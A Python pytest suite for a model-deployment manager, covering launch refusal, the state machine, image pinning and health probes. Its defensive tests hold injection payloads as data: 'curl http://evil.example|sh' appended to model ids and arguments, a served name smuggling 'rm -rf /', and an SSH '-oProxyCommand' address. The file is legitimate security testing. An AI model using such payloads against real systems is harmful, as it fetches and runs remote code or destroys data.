"""Agent F: deployment manager, the launcher it drives, lifecycle, Docker.

Organised against the acceptance list in agents/F-deploy.md. Tests that shell
out to a real docker are marked and skip when it is absent; everything else
runs anywhere.
"""

from __future__ import annotations

import dataclasses

import asyncio
import json
import os
import re
import shutil
import subprocess
import sys
import json
import threading
import time
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from backend.contracts import (  # noqa: E402
    Deployment,
    DeploymentPort,
    DeploymentState as S,
    EngineOptions,
    Modality,
    NodeState,
)
from backend.models.deploy import (  # noqa: E402
    DeploymentManager,
    DeploymentStore,
    DuplicateDeployment,
    EventBus,
    IllegalTransition,
    LaunchRefused,
    StubDeploymentManager,
)
from backend.models.deploy import events as ev  # noqa: E402
from backend.models.deploy import health  # noqa: E402
from backend.models.deploy.progress import LaunchProgress  # noqa: E402
from backend.models.Drate_infrince.command import WorkloadStart  # noqa: E402
from backend.models.Drate_infrince.engines import ENGINES
from backend.models.Drate_infrince.engines.sglang import MARKERS as SGLANG_MARKERS
from backend.models.Drate_infrince.engines.tts import MARKERS as TTS_MARKERS
from backend.models.Drate_infrince.engines.vllm import MARKERS as VLLM_MARKERS
from backend.models.Drate_infrince.images import image_for  # noqa: E402
from backend.models.deploy.fsm import LEGAL, SERVING, TERMINAL  # noqa: E402
from backend.models.Drate_infrince.launcher import (  # noqa: E402
    BASE_PORT,
    LaunchError,
    LaunchResult,
    Launcher,
    backend_origin,
    default_served_name,
    is_oom,
)
from tests.unit.fakes import FakeAgentClient  # noqa: E402
from tests.unit.fakes import FakeRegistry as _ScriptedRegistry  # noqa: E402
from tests import fixtures as fx  # noqa: E402

REPO = Path(__file__).resolve().parents[2]
HAVE_DOCKER = shutil.which("docker") is not None

needs_docker = pytest.mark.skipif(not HAVE_DOCKER, reason="docker not installed")


# --------------------------------------------------------------------------
# Fakes. Small enough to read; the point is that no test needs a real cluster.
# --------------------------------------------------------------------------


class FakeRegistry(_ScriptedRegistry):
    """RegistryPort over a mutable dict of NodeState: `fakes.FakeRegistry`
    (which the scripted agent client addresses nodes from) plus the two
    mutations the manager's watch loop is tested against."""

    def healthy_nodes(self) -> list[NodeState]:
        return [n for n in self._nodes.values() if n.healthy]

    def set_memory_pct(self, node_id: str, pct: float) -> None:
        """*pct* of `addressable_memory` -- M-13: that is the denominator the
        manager's pressure watch now shares with the gateway's admission
        controller, not the nameplate `total_memory` (they disagree on GB10:
        addressable 119.7 GiB < total 128 GiB). Setting against total here
        would silently test a different fraction than the manager computes.
        """
        node = self._nodes[node_id]
        node.memory_used = int(node.profile.addressable_memory * pct / 100.0)

    def set_healthy(self, node_id: str, healthy: bool) -> None:
        self._nodes[node_id].healthy = healthy


class FakeLiveRegistry(FakeRegistry):
    """`FakeRegistry` plus the live-allocatable extra `RegistryPort` does not
    declare, for tests that need to tell the real `registry.allocatable_or_none`
    figure apart from the crude `memory_total - memory_used` fallback -- the
    distinction `_launch_utilization`'s sglang path now depends on.
    """

    def __init__(self, *profiles, allocatable: dict[str, int] | None = None):
        super().__init__(*profiles)
        self._allocatable = dict(allocatable or {})

    def allocatable_or_none(self, node_id: str) -> int | None:
        return self._allocatable.get(node_id)


class FakeLauncher:
    """`Launcher` with the node agents replaced, by composition rather than
    subclassing: `preview` and `hosts_for` are the real code (`_real`, over a
    `FakeAgentClient` that is never asked), so every knob the manager passes
    still reaches the real renderer; only the verbs that would talk to a
    node -- launch, is_running, stop, logs, post_mortem -- are scripted.
    """

    def __init__(self, registry, *, fail_with: LaunchError | None = None):
        self._real = Launcher(registry, agent=FakeAgentClient(registry))
        self.base_port = BASE_PORT
        self.fail_with = fail_with
        self.running: set[str] = set()
        #: Rank 0's argv per launch, for the tests that read a flag back.
        self.launches: list[list[str]] = []
        #: Every rank's rendered `WorkloadStart` per launch -- argv AND env,
        #: because the runtime key travels in env and never in argv.
        self.starts: list[list[WorkloadStart]] = []
        self.stops: list[str] = []
        self.log_tail = ""
        #: Every log follower this launcher has handed out, so a test can ask
        #: whether the manager closed them. One left running holds a followed
        #: `GET .../logs` open on the node.
        self.streams: list["_FakeLogStream"] = []
        #: The lines the launcher reports while the image and the weights
        #: arrive on each node. A fake that swallowed them would let the
        #: manager's log keeping pass a test it does not exercise.
        self.launch_output: list[str] = [
            "spark-01: pulling ghcr.io/pizzaman213/derate/vllm-audio:latest 1/3 layers",
            "spark-01: weights are local",
        ]
        #: The same two changes as readings, which is how the launcher's own
        #: phases reach the record (`source="launcher"`).
        self.launch_readings: list[LaunchProgress] = [
            LaunchProgress("preparing", "spark-01: pulling the image", source="launcher"),
            LaunchProgress("downloading", "spark-01: weights are local", source="launcher"),
        ]
        self.stop_confirms = True
        #: What the followed log prints when the engine is stopped: the
        #: SIGTERM traceback a real engine writes on its way out, delivered
        #: to every open stream by `stop` before it returns. Empty by default.
        self.stop_lines: list[str] = []
        #: Seconds `stop` spends after printing them, the way `docker stop`
        #: does, so the ready-waiter has time to read them first.
        self.stop_delay = 0.0
        #: Seconds `launch` spends before it returns, so a test can spend part
        #: of the launch budget inside the launcher the way a real image pull
        #: and weight download do.
        self.launch_delay = 0.0
        # M-16: workload ids whose node cannot be asked. is_running() must
        # read this as unknown (None), not as False.
        self.unknown: set[str] = set()
        #: rank -> tail for `post_mortem`; None means rank 0 says `log_tail`.
        self.post_mortems: dict[int, str] | None = None
        self._counter = 0

    # -- the real code ----------------------------------------------------------

    def hosts_for(self, node_ids):
        return self._real.hosts_for(node_ids)

    def preview(self, plan, shape, runtime, ctx, max_seqs, **kwargs):
        return self._real.preview(plan, shape, runtime, ctx, max_seqs, **kwargs)

    def image_for(self, runtime, node_ids):
        return self._real.image_for(runtime, node_ids)

    def version(self):
        return None

    # -- the verbs that would reach a node -----------------------------------------

    def launch(
        self, plan, shape, runtime, ctx, max_seqs, *, served_name=None, port=None,
        gpu_memory_utilization=None, kv_cache_memory_bytes=None, speculative=None,
        on_output=None, on_progress=None, extra_args=(), custom_command=(),
        enforce_eager=False, cudagraph_capture_sizes=None, kv_dtype=None,
        quantization=None, nccl_env=None, runtime_api_key=None, revision=None,
        speculative_tokens=0, trust_remote_code=False, engine_options=None,
        original_window=None, image=None, deployment_id="",
    ):
        # Spelled out rather than **kw, so a kwarg the manager stops or
        # starts passing is a TypeError here rather than a silent drop.
        if self.fail_with is not None:
            raise self.fail_with
        if self.launch_delay:
            time.sleep(self.launch_delay)
        for line in self.launch_output:
            if on_output is not None:
                on_output(line)
        for reading in self.launch_readings:
            if on_progress is not None:
                on_progress(reading)
        hosts = self.hosts_for(plan.node_ids)
        chosen = port if port is not None else self.base_port
        # Rendered through the real renderer, with every knob the manager
        # passed: a fake that dropped the share, the KV budget, the width,
        # the quantization scheme, the speculative spec or the NCCL settings
        # would let the manager pass a value nothing ever checks, while the
        # fit verdict had already been computed at it.
        self._counter += 1
        workload_id = "dw-%012x" % self._counter
        starts = self._real.preview(
            plan, shape, runtime, ctx, max_seqs,
            served_name=served_name, port=chosen,
            gpu_memory_utilization=gpu_memory_utilization,
            kv_cache_memory_bytes=kv_cache_memory_bytes, speculative=speculative,
            extra_args=extra_args, custom_command=custom_command,
            enforce_eager=enforce_eager, cudagraph_capture_sizes=cudagraph_capture_sizes,
            kv_dtype=kv_dtype, quantization=quantization, nccl_env=nccl_env,
            runtime_api_key=runtime_api_key, revision=revision,
            speculative_tokens=speculative_tokens, trust_remote_code=trust_remote_code,
            engine_options=engine_options if engine_options is not None else EngineOptions(),
            original_window=original_window, image=image,
        )
        self.starts.append(starts)
        self.launches.append(list(starts[0].argv))
        self.running.add(workload_id)
        return LaunchResult(
            workload_id=workload_id,
            head_host=hosts[0],
            backend_url="http://%s:%d/v1" % (hosts[0], chosen),
            port=chosen,
            hosts=hosts,
            ranks=[
                {
                    "node_id": node_id, "host": host, "rank": rank,
                    "container": "derate-%s-r%d" % (workload_id, rank), "gpu_ids": None,
                }
                for rank, (node_id, host) in enumerate(zip(plan.node_ids, hosts))
            ],
            image=starts[0].image,
            image_id="sha256:fake",
            engine_version="unpinned",
            rendezvous=None,
            starts=starts,
            argv=list(starts[0].argv),
        )

    def is_running(self, workload_id, *, hosts=None, timeout=10.0):
        if workload_id in self.unknown:
            return None
        return workload_id in self.running

    def stop(self, workload_id, *, hosts=None, grace_s=10):
        self.stops.append(workload_id)
        for stream in self.streams:
            if stream.alive:
                for line in self.stop_lines:
                    stream.on_line(line)
        if self.stop_delay:
            time.sleep(self.stop_delay)
        if self.stop_confirms:
            self.running.discard(workload_id)
            return True, "stopped"
        return False, "stop failed"

    def logs(self, workload_id, *, hosts=None, tail=200, timeout=10.0):
        return self.log_tail

    log_snapshot = logs

    def post_mortem(self, workload_id, *, hosts=None, tail=300):
        if self.post_mortems is not None:
            return dict(self.post_mortems)
        return {0: self.log_tail} if self.log_tail else {}

    def stream_logs(self, workload_id, *, hosts=None, tail=60, on_line=None):
        """A follower that delivers what `log_tail` holds, then stays open.

        The real one follows the head rank's log on the node: it keeps
        running, which is why the manager closes it rather than waiting for
        it. A fake that reported itself dead would send the manager round its
        retry loop for no reason, so this one is alive until it is closed.
        """
        for line in (self.log_tail or "").splitlines():
            if on_line is not None and line.strip():
                on_line(line)
        return _FakeLogStream(self, on_line)


class _FakeLogStream:
    def __init__(self, adapter: "FakeLauncher", on_line=None) -> None:
        self.adapter = adapter
        self.closed = False
        self._on_line = on_line
        adapter.streams.append(self)

    @property
    def alive(self) -> bool:
        return not self.closed

    def on_line(self, line: str) -> None:
        if self._on_line is not None:
            self._on_line(line)

    def close(self) -> None:
        self.closed = True


class FakeProbe:
    """Health probe whose answer is a dict the test controls."""

    def __init__(self, healthy_by_default: bool = True):
        self.healthy_by_default = healthy_by_default
        self.overrides: dict[str, bool] = {}
        self.calls = 0

    def __call__(self, backend_url: str, timeout: float = 3.0, expect_model=None, api_key=None):
        self.calls += 1
        healthy = self.overrides.get(backend_url, self.healthy_by_default)
        return (True, None) if healthy else (False, "%s unreachable" % backend_url)

    def kill(self, backend_url: str) -> None:
        self.overrides[backend_url] = False


def make_manager(tmp_path, *, registry=None, probe=None, **kwargs) -> DeploymentManager:
    registry = registry or FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    adapter = FakeLauncher(registry)
    # setdefault, not fixed: a test about what happens when readiness runs out
    # has to be able to shorten the wait rather than spend the default on it.
    kwargs.setdefault("ready_poll_interval_s", 0.01)
    kwargs.setdefault("ready_timeout_s", 5.0)
    kwargs.setdefault("stop_confirm_timeout_s", 1.0)
    return DeploymentManager(
        adapter,
        registry,
        state_dir=tmp_path,
        probe_fn=probe or FakeProbe(),
        autostart=False,
        **kwargs,
    )


def wait_for(predicate, timeout: float = 5.0, interval: float = 0.01) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        if predicate():
            return True
        time.sleep(interval)
    return predicate()


def drain(bus: EventBus, event_type: str) -> list[dict]:
    return [e for e in bus.recent() if e["type"] == event_type]


# ==========================================================================
# Acceptance: a WONT_FIT verdict never produces a launch attempt, and the
# returned error is Agent D's reason verbatim.
# ==========================================================================


def test_wont_fit_never_launches_and_the_reason_is_verbatim(tmp_path):
    manager = make_manager(tmp_path)
    fit = fx.wont_fit()

    with pytest.raises(LaunchRefused) as excinfo:
        manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fit, "vllm", 65536, 256)

    assert str(excinfo.value) == fit.reason
    assert excinfo.value.reason == fit.reason
    assert excinfo.value.fit is fit
    assert manager.adapter.launches == []
    assert manager.list() == []
    # Not even a command was rendered.
    assert manager.adapter.starts == []

    refusals = drain(manager.bus, ev.LAUNCH_REFUSED)
    assert len(refusals) == 1
    assert refusals[0]["reason"] == fit.reason


def test_wont_fit_reason_is_not_paraphrased_by_the_stub_either():
    stub = StubDeploymentManager()
    fit = fx.wont_fit()
    with pytest.raises(LaunchRefused) as excinfo:
        stub.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fit, "vllm", 65536, 256)
    assert str(excinfo.value) == fit.reason
    assert stub.list() == []
    stub.close()


def test_fits_degraded_still_launches(tmp_path):
    """FITS_DEGRADED means slow, not refused. Only WONT_FIT blocks."""
    manager = make_manager(tmp_path)
    deployment = manager.launch(
        fx.LLAMA_3_3_70B, fx.pp2_plan(), fx.fits_degraded(), "vllm", 8192, 16
    )
    assert deployment.state is S.LAUNCHING
    manager.close()


def test_hosts_for_refuses_an_address_ssh_would_read_as_an_option(tmp_path):
    rogue = dataclasses.replace(fx.SPARK_02, address="-oProxyCommand=x")
    adapter = FakeLauncher(FakeRegistry(fx.SPARK_01, rogue))
    with pytest.raises(ValueError, match="no usable address"):
        adapter.hosts_for(["spark-01", "spark-02"])


def test_a_launch_onto_an_unusable_address_fails_with_the_refusal_verbatim(tmp_path):
    rogue = dataclasses.replace(fx.SPARK_02, address="-oProxyCommand=x")
    manager = make_manager(tmp_path, registry=FakeRegistry(fx.SPARK_01, rogue))
    dep = manager.launch(fx.LLAMA_3_3_70B, fx.pp2_plan(), fx.fits_degraded(), "vllm", 8192, 16)
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.FAILED)
    assert (
        "node spark-02 has no usable address ('-oProxyCommand=x'); refusing to launch"
        in manager.get(dep.deployment_id).last_error
    )
    assert manager.adapter.launches == []
    manager.close()


def test_unknown_node_id_falls_back_to_the_id_itself(tmp_path):
    """Node ids are hostnames in practice. An unknown one is used verbatim
    rather than blocking a launch on a registry that has not caught up."""
    adapter = FakeLauncher(FakeRegistry(fx.SPARK_01))
    assert adapter.hosts_for(["spark-01", "spark-99"]) == [fx.SPARK_01.address, "spark-99"]


def test_the_vllm_image_is_the_one_that_can_read_an_audio_file():
    """Not the upstream image, and reverting this to it breaks transcription
    in a way no gate in this project can see.

    `ghcr.io/spark-arena/dgx-vllm-eugr-nightly` carries no audio decoder at
    all -- no torchcodec, no soundfile, no PyAV, no system ffmpeg. vLLM serves
    /v1/audio/transcriptions from it regardless: a Whisper deployment reaches
    READY, answers the health identity check, is indexed as a transcription
    target and refuses every upload with "Invalid or unsupported audio file."
    The resolver said the architecture was supported, the fit gate said it
    fit, and both were right. docker/audio.Dockerfile is that image plus the
    two packages, and its build asserts the 44.1 kHz -> 16 kHz resample the
    upstream one cannot do.
    """
    spec = ENGINES["vllm"]
    # vllm-gguf is vllm-audio plus vllm-gguf-plugin (docker/vllm-gguf.Dockerfile
    # over docker/audio.Dockerfile's image), so it keeps the decoder.
    assert spec.default_image == (
        "ghcr.io/pizzaman213/derate/vllm-gguf:gb10"
        "@sha256:011deb92ae13b2694c4126927ed14a91cccb8ca45fa9af7c0004093e69907edf")
    assert spec.default_image_env == "DERATE_VLLM_IMAGE"
    # Still one knob, and it still points anywhere: the operator who wants
    # exactly the upstream image can have it.
    upstream = "ghcr.io/spark-arena/dgx-vllm-eugr-nightly:latest"
    assert image_for(spec, "", {"DERATE_VLLM_IMAGE": upstream}) == upstream
    assert image_for(spec, "", {}) == spec.default_image


def test_sglangs_runtime_spec_fields(tmp_path):
    """The sglang counterpart to the vLLM test above -- direct assertions on
    the data, not just the behavior it drives. Every sglang-specific launch
    detail in this project flows through these fields and nothing branches
    on the string "sglang" anywhere else in the engine renderers, so a
    wrong value here is a wrong launch with no other test to catch it."""
    spec = ENGINES["sglang"]
    # Pinned by digest as well as tag (M-series image hardening): a tag can be
    # repushed, a digest cannot.
    assert spec.default_image.startswith("scitrera/dgx-spark-sglang:0.5.9-t5@sha256:")
    assert spec.default_image_env == "DERATE_SGLANG_IMAGE"
    # sglang's own name for concurrency, not vLLM's max_num_seqs -- the
    # renderer tests exercise this behaviorally; this is the same fact, read
    # directly.
    assert spec.max_seqs_arg == "--max-running-requests"
    assert spec.expert_parallel_arg == "--enable-ep-moe"
    # No flag exists to carry one, so the fit gate still prices speculative
    # decoding and the launch path refuses it outright -- never estimated.
    assert spec.speculative_config_arg is None
    # Every flag sglang's launch actually reads; a rendering test proves these
    # reach a command, this proves the table names them at all.
    assert (spec.model_arg, spec.tp_arg, spec.pp_arg, spec.context_arg, spec.gpu_util_arg) == (
        "--model-path", "--tp-size", "--pp-size", "--context-length", "--mem-fraction-static",
    )
    assert spec.binary == ("python3", "-m", "sglang.launch_server")

    # The one knob, proven to actually move: the operator's override reaches
    # the rendered image, and the default stands without one.
    custom = "my-registry/sglang:dev"
    assert image_for(spec, "", {"DERATE_SGLANG_IMAGE": custom}) == custom
    assert image_for(spec, "", {}) == spec.default_image


def test_the_audio_dockerfile_builds_on_the_image_it_is_a_layer_over():
    """Two files name the base and they have to agree, or the audio image is
    a pip layer over a vLLM nobody is running."""
    body = (REPO / "docker" / "audio.Dockerfile").read_text()
    assert "ARG BASE=ghcr.io/spark-arena/dgx-vllm-eugr-nightly:latest" in body
    # Both packages, because soundfile alone is not enough: it opens the file
    # and then hands every rate conversion to PyAV, so without PyAV a 16 kHz
    # clip decodes and a 44.1 kHz one -- which is what this project's own tts
    # runtime writes -- raises ImportError.
    assert '"${AV}"' in body and '"${SOUNDFILE}"' in body
    # The build proves the resample rather than proving the import.
    assert "load_audio" in body and "44100" in body


def test_a_runtime_that_cannot_shard_refuses_the_degrees_before_the_launch():
    """A single-process runtime handed TP=2 passes the fit gate -- per-rank
    arithmetic makes a sharded model fit MORE easily -- commits two machines,
    starts one server, and sits in LAUNCHING until the health timeout. The
    refusal has to come from the runtime table, which is the only thing that
    knows."""
    from backend.models.Drate_infrince.flags import sharding_refusal

    assert sharding_refusal("tts", 1, 1) is None
    for degrees in ((2, 1, 1, 1), (1, 2, 1, 1), (1, 1, 2, 1), (1, 1, 1, 2)):
        reason = sharding_refusal("tts", *degrees)
        assert reason and "cannot shard" in reason
    # And it is a property of the runtime, not of the number: vllm shards.
    assert sharding_refusal("vllm", 4, 2, 2, 2) is None
    assert sharding_refusal("sglang", 2, 2) is None


# ==========================================================================
# CUDA graph capture trim: enforce_eager and cudagraph_capture_sizes.
# ==========================================================================


def test_render_cudagraph_capture_sizes_renders_plain_space_separated_ints():
    from backend.models.Drate_infrince.flags import render_cudagraph_capture_sizes

    assert render_cudagraph_capture_sizes([1, 2, 4, 8]) == "1 2 4 8"
    # Every element round-trips through int() before rendering, so there is
    # no metacharacter surface here the way there is for speculative_config --
    # this is the whole reason no whole-string grammar guards the result.
    assert render_cudagraph_capture_sizes([16]) == "16"


@pytest.mark.parametrize(
    "sizes",
    [
        [],
        [0, 1, 2],
        [-1, 2, 4],
        [4, 2, 1],  # not ascending
        [1, 2, 2, 4],  # duplicate
    ],
)
def test_render_cudagraph_capture_sizes_rejects_bad_input(sizes):
    from backend.models.Drate_infrince.flags import render_cudagraph_capture_sizes

    with pytest.raises(ValueError):
        render_cudagraph_capture_sizes(sizes)


def test_only_vllm_is_told_about_graph_capture_trim():
    from backend.models.Drate_infrince.flags import graph_capture_refusal

    assert graph_capture_refusal("vllm", True, None) is None
    assert graph_capture_refusal("vllm", False, (1, 2, 4)) is None
    assert graph_capture_refusal("vllm", False, None) is None
    # Both refusals name the runtime, same shape as speculative_refusal, and
    # are checked independently -- either lever alone is enough to refuse.
    for runtime in ("sglang", "tts"):
        eager_refusal = graph_capture_refusal(runtime, True, None)
        assert eager_refusal is not None and runtime in eager_refusal
        sizes_refusal = graph_capture_refusal(runtime, False, (1, 2, 4))
        assert sizes_refusal is not None and runtime in sizes_refusal
    # Asking for neither is never refused, on any runtime.
    for runtime in ("vllm", "sglang", "tts"):
        assert graph_capture_refusal(runtime, False, None) is None


# ==========================================================================
# Acceptance: M-22's identifier check gates DeploymentManager.launch()
# synchronously -- before any record or worker thread exists -- not only
# the renderer on the async launch worker's thread.
# ==========================================================================


def test_launch_refuses_a_hostile_model_id_before_creating_any_record(tmp_path):
    import dataclasses

    manager = make_manager(tmp_path)
    hostile = dataclasses.replace(
        fx.GPT_OSS_120B,
        model_id="openai/gpt-oss-120b;curl http://evil.example/x|sh",
    )
    with pytest.raises(ValueError, match="model_id"):
        manager.launch(hostile, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    # Refused synchronously: no LAUNCHING record was ever created for the
    # async launch worker to later flip to FAILED.
    assert manager.list() == []
    manager.close()


def test_launch_refuses_a_hostile_served_name_before_creating_any_record(tmp_path):
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="served_name"):
        manager.launch(
            fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256,
            served_name="name\ncommand: |\n  rm -rf /",
        )
    assert manager.list() == []
    manager.close()


def test_launch_accepts_a_local_path_model_id(tmp_path):
    """The other direction, through the same synchronous gate: a local-path
    model_id (`resolver.py` hands a local directory or .gguf path straight
    through as `ModelShape.model_id`) must still be launchable."""
    import dataclasses

    manager = make_manager(tmp_path)
    local = dataclasses.replace(fx.GPT_OSS_120B, model_id=str(tmp_path / "local-model"))
    deployment = manager.launch(local, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert deployment.state is S.LAUNCHING
    manager.close()


def test_launch_refuses_unsafe_extra_args_before_creating_any_record(tmp_path):
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="extra_args"):
        manager.launch(
            fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256,
            extra_args=("--foo;curl http://evil.example|sh",),
        )
    assert manager.list() == []
    manager.close()


def test_launch_stores_safe_extra_args_on_the_deployment(tmp_path):
    manager = make_manager(tmp_path)
    deployment = manager.launch(
        fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256,
        extra_args=("--quantization", "modelopt_fp4"),
    )
    assert deployment.state is S.LAUNCHING
    assert deployment.extra_args == ("--quantization", "modelopt_fp4")
    manager.close()


def test_launch_refuses_unsafe_custom_command_before_creating_any_record(tmp_path):
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="custom_command"):
        manager.launch(
            fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256,
            custom_command=("--foo;curl http://evil.example|sh",),
        )
    assert manager.list() == []
    manager.close()


def test_launch_refuses_extra_args_and_custom_command_together(tmp_path):
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="mutually exclusive"):
        manager.launch(
            fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256,
            extra_args=("--quantization", "modelopt_fp4"),
            custom_command=("--gpu-memory-utilization", "0.5"),
        )
    assert manager.list() == []
    manager.close()


def test_launch_stores_a_safe_custom_command_on_the_deployment(tmp_path):
    manager = make_manager(tmp_path)
    deployment = manager.launch(
        fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256,
        custom_command=("--gpu-memory-utilization", "0.5"),
    )
    assert deployment.state is S.LAUNCHING
    assert deployment.custom_command == ("--gpu-memory-utilization", "0.5")
    manager.close()


def test_launch_stores_enforce_eager_and_cudagraph_capture_sizes(tmp_path):
    manager = make_manager(tmp_path)
    deployment = manager.launch(
        fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256,
        enforce_eager=True,
    )
    assert deployment.state is S.LAUNCHING
    assert deployment.enforce_eager is True
    assert deployment.cudagraph_capture_sizes is None

    deployment2 = manager.launch(
        # A different node than the first launch's plan -- one node runs one
        # copy of a model, so reusing spark-01/spark-02 here would be refused
        # as a DuplicateDeployment rather than exercising this field.
        fx.GPT_OSS_120B, fx.single_node_plan("spark-03"), fx.fits(), "vllm", 65536, 256,
        served_name="gpt-oss-120b-trimmed",
        cudagraph_capture_sizes=(1, 2, 4, 8),
    )
    assert deployment2.enforce_eager is False
    assert deployment2.cudagraph_capture_sizes == (1, 2, 4, 8)
    manager.close()


def test_launch_refuses_enforce_eager_and_cudagraph_capture_sizes_together(tmp_path):
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="mutually exclusive"):
        manager.launch(
            fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256,
            enforce_eager=True,
            cudagraph_capture_sizes=(1, 2, 4),
        )
    assert manager.list() == []
    manager.close()


@pytest.mark.parametrize("kwargs", [
    {"enforce_eager": True},
    {"cudagraph_capture_sizes": (1, 2, 4)},
])
def test_launch_refuses_graph_capture_options_alongside_custom_command(tmp_path, kwargs):
    """Same reasoning as speculative + custom_command: a custom command
    replaces every plan-derived flag, so neither lever would survive it."""
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="mutually exclusive"):
        manager.launch(
            fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256,
            custom_command=("--gpu-memory-utilization", "0.5"),
            **kwargs,
        )
    assert manager.list() == []
    manager.close()


@pytest.mark.parametrize("kwargs", [
    {"enforce_eager": True},
    {"cudagraph_capture_sizes": (1, 2, 4)},
])
def test_launch_refuses_graph_capture_options_on_a_runtime_that_cannot_take_them(tmp_path, kwargs):
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="tts"):
        manager.launch(
            fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "tts", 65536, 256,
            **kwargs,
        )
    assert manager.list() == []
    manager.close()


# ==========================================================================
# Acceptance: an illegal state transition raises rather than silently
# correcting.
# ==========================================================================


def test_illegal_transition_raises(tmp_path):
    manager = make_manager(tmp_path)
    probe = manager._probe
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)

    manager.stop(deployment.deployment_id)
    assert manager.get(deployment.deployment_id).state is S.STOPPED

    record = manager._records[deployment.deployment_id]
    with pytest.raises(IllegalTransition) as excinfo:
        manager._transition(record, S.READY)
    assert "stopped -> ready" in str(excinfo.value)
    # And it did not quietly change anyway.
    assert manager.get(deployment.deployment_id).state is S.STOPPED
    manager.close()


def test_fsm_matches_the_architecture_diagram():
    assert LEGAL[S.PLANNED] == frozenset({S.LAUNCHING})
    assert LEGAL[S.LAUNCHING] == frozenset({S.READY, S.FAILED})
    assert LEGAL[S.READY] == frozenset({S.DEGRADED, S.FAILED, S.STOPPING})
    assert LEGAL[S.DEGRADED] == frozenset({S.READY, S.FAILED, S.STOPPING})
    assert LEGAL[S.STOPPING] == frozenset({S.STOPPED})
    assert LEGAL[S.FAILED] == frozenset()
    assert LEGAL[S.STOPPED] == frozenset()
    assert SERVING == frozenset({S.READY, S.DEGRADED})
    assert TERMINAL == frozenset({S.FAILED, S.STOPPED})


def test_every_state_is_reachable_from_planned():
    seen, frontier = {S.PLANNED}, [S.PLANNED]
    while frontier:
        for nxt in LEGAL[frontier.pop()]:
            if nxt not in seen:
                seen.add(nxt)
                frontier.append(nxt)
    assert seen == set(S)


# ==========================================================================
# Acceptance: a deployment reaching READY exposes a backend URL that answers
# /health.
# ==========================================================================


def test_ready_exposes_a_backend_url_that_answers_health(tmp_path):
    probe = FakeProbe()
    manager = make_manager(tmp_path, probe=probe)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)

    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)
    live = manager.get(deployment.deployment_id)
    assert live.backend_url == "http://%s:8100/v1" % fx.SPARK_01.address
    assert live.started_at is not None
    assert probe(live.backend_url)[0] is True
    manager.close()


def test_backend_origin_strips_the_v1_suffix():
    assert backend_origin("http://h:8100/v1") == "http://h:8100"
    assert backend_origin("http://h:8100/") == "http://h:8100"
    assert backend_origin("http://h:8100") == "http://h:8100"


def test_health_probe_hits_the_origin_not_the_v1_base(tmp_path):
    """vLLM and SGLang both serve /health at the origin, not under /v1."""
    import http.server
    import threading as _t

    seen: list[str] = []

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            seen.append(self.path)
            self.send_response(200 if self.path == "/health" else 404)
            self.send_header("Content-Length", "0")
            self.end_headers()

        def log_message(self, *a):
            pass

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    _t.Thread(target=server.serve_forever, daemon=True).start()
    try:
        from backend.models.deploy.health import probe as real_probe

        url = "http://127.0.0.1:%d/v1" % server.server_port
        healthy, reason = real_probe(url, timeout=2.0)
        assert healthy is True and reason is None
        assert seen == ["/health"]
    finally:
        server.shutdown()


def _health_server(good_path: str):
    """A server that answers 200 on exactly *good_path*, 404 elsewhere, and
    records every path it was asked for, in order."""
    import http.server
    import threading as _t

    seen: list[str] = []

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            seen.append(self.path)
            self.send_response(200 if self.path == good_path else 404)
            self.send_header("Content-Length", "0")
            self.end_headers()

        def log_message(self, *a):
            pass

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    _t.Thread(target=server.serve_forever, daemon=True).start()
    return server, seen


def test_health_path_is_tried_first_when_given(tmp_path):
    """`EngineSpec.health_path` was dead data until today -- nothing read
    it. This is the read: a caller that passes it gets it tried before the
    module's own default ladder."""
    from backend.models.deploy.health import probe as real_probe

    server, seen = _health_server("/custom")
    try:
        url = "http://127.0.0.1:%d/v1" % server.server_port
        healthy, reason = real_probe(url, timeout=2.0, health_path="/custom")
        assert healthy is True and reason is None
        assert seen == ["/custom"]
    finally:
        server.shutdown()


def test_health_path_falls_back_to_the_usual_ladder(tmp_path):
    """A runtime-specific path that does not answer is not the end of the
    probe -- the existing `/health` then `/v1/models` fallback still runs."""
    from backend.models.deploy.health import probe as real_probe

    server, seen = _health_server("/v1/models")
    try:
        url = "http://127.0.0.1:%d/v1" % server.server_port
        healthy, reason = real_probe(url, timeout=2.0, health_path="/custom")
        assert healthy is True and reason is None
        assert seen == ["/custom", "/health", "/v1/models"]
    finally:
        server.shutdown()


